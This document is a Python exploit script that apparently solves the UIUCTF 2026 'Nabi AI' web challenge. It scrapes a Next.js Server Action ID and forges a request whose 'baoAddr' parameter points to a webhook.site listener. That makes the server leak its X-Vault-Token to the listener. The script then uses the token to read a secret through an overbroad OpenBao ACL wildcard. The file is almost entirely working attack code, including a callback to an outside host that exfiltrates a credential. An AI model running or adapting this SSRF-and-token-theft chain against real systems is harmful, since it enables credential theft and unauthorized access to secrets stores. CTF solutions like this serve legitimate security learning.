#!/usr/bin/env python3
"""
UIUCTF 2026 - Web / Nabi AI Exploit PoC
Vulnerabilities:
  1. Next.js Server Action Deprecated Parameter SSRF (Header Forwarding / Credential Leak)
  2. OpenBao / HashiCorp Vault Overbroad ACL Single-Segment Wildcard ('secret/data/+')
Technique:
  - Scrapes client bundle for dynamic Server Action ID (Flight/RSC)
  - Forges RSC HTTP POST with 'baoAddr' pointing to attacker listener
  - Intercepts outbound 'X-Vault-Token' header from the Next.js server
  - Uses leaked token to query OpenBao 'secret/data/flag' (allowed by '+' wildcard)
  - Submits recovered 'FLAG_API_KEY' via 'x-api-token' header to Flag Service
"""

import argparse
import json
import re
import sys
import time
from urllib.error import HTTPError, URLError
from urllib.parse import urljoin
from urllib.request import Request, urlopen


WEBHOOK_API = "https://webhook.site"
ACTION_PATTERN = re.compile(
    r'\("([0-9a-f]{40,64})",[^)]{0,400}"sendMessage"\)'
)
SCRIPT_PATTERN = re.compile(r'<script[^>]+src="([^"]+\.js[^"]*)"')


def request(url, *, data=None, headers=None, method=None, timeout=20):
    req = Request(url, data=data, headers=headers or {}, method=method)
    with urlopen(req, timeout=timeout) as response:
        return response.status, response.read(), dict(response.headers)


def request_json(url, *, data=None, headers=None, method=None, timeout=20):
    status, body, _ = request(
        url,
        data=data,
        headers=headers,
        method=method,
        timeout=timeout,
    )
    try:
        return status, json.loads(body)
    except json.JSONDecodeError as exc:
        raise RuntimeError(f"Non-JSON response from {url}: {body[:200]!r}") from exc


def discover_action_id(challenge_url):
    """Parses Next.js HTML and scripts to extract the ephemeral sendMessage Server Action ID."""
    _, page, _ = request(challenge_url)
    html = page.decode("utf-8", errors="replace")
    scripts = SCRIPT_PATTERN.findall(html)

    for source in scripts:
        script_url = urljoin(challenge_url, source)
        try:
            _, script, _ = request(script_url)
            match = ACTION_PATTERN.search(script.decode("utf-8", errors="replace"))
            if match:
                return match.group(1)
        except URLError:
            continue

    raise RuntimeError("Could not find the sendMessage Server Action ID in client bundles")


def create_webhook():
    """Spins up a temporary webhook listener on webhook.site."""
    _, payload = request_json(
        f"{WEBHOOK_API}/token",
        data=b"",
        headers={"Accept": "application/json"},
        method="POST",
    )
    webhook_id = payload["uuid"]
    return webhook_id, f"{WEBHOOK_API}/{webhook_id}"


def trigger_token_leak(challenge_url, action_id, callback_url):
    """Sends an RSC Server Action POST request injecting baoAddr."""
    payload = json.dumps(
        [
            {
                "conversationId": "$undefined",
                "content": "Hello",
                "baoAddr": callback_url,
            }
        ],
        separators=(",", ":"),
    ).encode()
    headers = {
        "Accept": "text/x-component",
        "Content-Type": "text/plain;charset=UTF-8",
        "Next-Action": action_id,
        "Origin": challenge_url.rstrip("/"),
    }

    try:
        request(challenge_url, data=payload, headers=headers, method="POST", timeout=30)
    except HTTPError as exc:
        # Expected: webhook won't return valid KV v2 JSON, causing Next.js handler
        # to throw after it has already initiated the outbound request with X-Vault-Token.
        exc.read()


def wait_for_app_token(webhook_id, timeout=25):
    """Polls webhook.site for incoming HTTP GET request and extracts X-Vault-Token header."""
    deadline = time.monotonic() + timeout
    requests_url = f"{WEBHOOK_API}/token/{webhook_id}/requests?sorting=newest"

    while time.monotonic() < deadline:
        _, payload = request_json(requests_url)
        for captured in payload.get("data", []):
            headers = {
                name.lower(): value
                for name, value in captured.get("headers", {}).items()
            }
            token = headers.get("x-vault-token")
            if isinstance(token, list) and token:
                return token[0]
            if isinstance(token, str):
                return token
        time.sleep(0.7)

    raise RuntimeError("Timed out waiting for forwarded X-Vault-Token on webhook listener")


def read_flag_api_key(openbao_url, app_token):
    """Queries OpenBao endpoint /v1/secret/data/flag using leaked token."""
    secret_url = urljoin(openbao_url.rstrip("/") + "/", "v1/secret/data/flag")
    _, payload = request_json(
        secret_url,
        headers={"X-Vault-Token": app_token},
    )
    try:
        return payload["data"]["data"]["FLAG_API_KEY"]
    except (KeyError, TypeError) as exc:
        raise RuntimeError("FLAG_API_KEY was missing in OpenBao secret response") from exc


def read_flag(flag_service_url, flag_api_key):
    """Authenticates to the target flag service with x-api-token header."""
    _, payload = request_json(
        flag_service_url,
        headers={"x-api-token": flag_api_key},
    )
    try:
        return payload["flag"]
    except (KeyError, TypeError) as exc:
        raise RuntimeError("Flag field absent in flag-service response") from exc


def parse_args():
    parser = argparse.ArgumentParser(
        description="Solve UIUCTF 2026 Nabi AI using Server Action SSRF & OpenBao ACL glob."
    )
    parser.add_argument("--challenge", required=True, help="Nabi AI base URL (Next.js app)")
    parser.add_argument("--openbao", required=True, help="OpenBao base URL")
    parser.add_argument(
        "--flag-service",
        required=True,
        help="Flag service base URL",
    )
    return parser.parse_args()


def main():
    args = parse_args()
    challenge_url = args.challenge.rstrip("/") + "/"
    openbao_url = args.openbao.rstrip("/") + "/"
    flag_service_url = args.flag_service.rstrip("/") + "/"

    try:
        print("[*] Phase 1: Scraping Next.js bundles for sendMessage Server Action ID...")
        action_id = discover_action_id(challenge_url)
        print(f"[+] Discovered Next-Action ID: {action_id}")

        print("[*] Phase 2: Provisioning ephemeral HTTP request collector...")
        webhook_id, callback_url = create_webhook()
        print(f"[+] Listener active: {callback_url}")

        print("[*] Phase 3: Triggering Server Action SSRF with baoAddr override...")
        trigger_token_leak(challenge_url, action_id, callback_url)

        print("[*] Phase 4: Intercepting forwarded X-Vault-Token header...")
        app_token = wait_for_app_token(webhook_id)
        print(f"[+] Acquired OpenBao App Token: {app_token}")

        print("[*] Phase 5: Exploiting OpenBao ACL glob '+' on 'secret/data/flag'...")
        flag_api_key = read_flag_api_key(openbao_url, app_token)
        print(f"[+] Recovered FLAG_API_KEY: {flag_api_key}")

        print("[*] Phase 6: Submitting key to Flag Service via 'x-api-token'...")
        flag = read_flag(flag_service_url, flag_api_key)
        print(f"\n[💎] EXPLOIT SUCCESSFUL! FLAG: {flag}\n")
    except (HTTPError, URLError, KeyError, RuntimeError) as exc:
        print(f"[-] Exploit failed: {exc}", file=sys.stderr)
        return 1

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
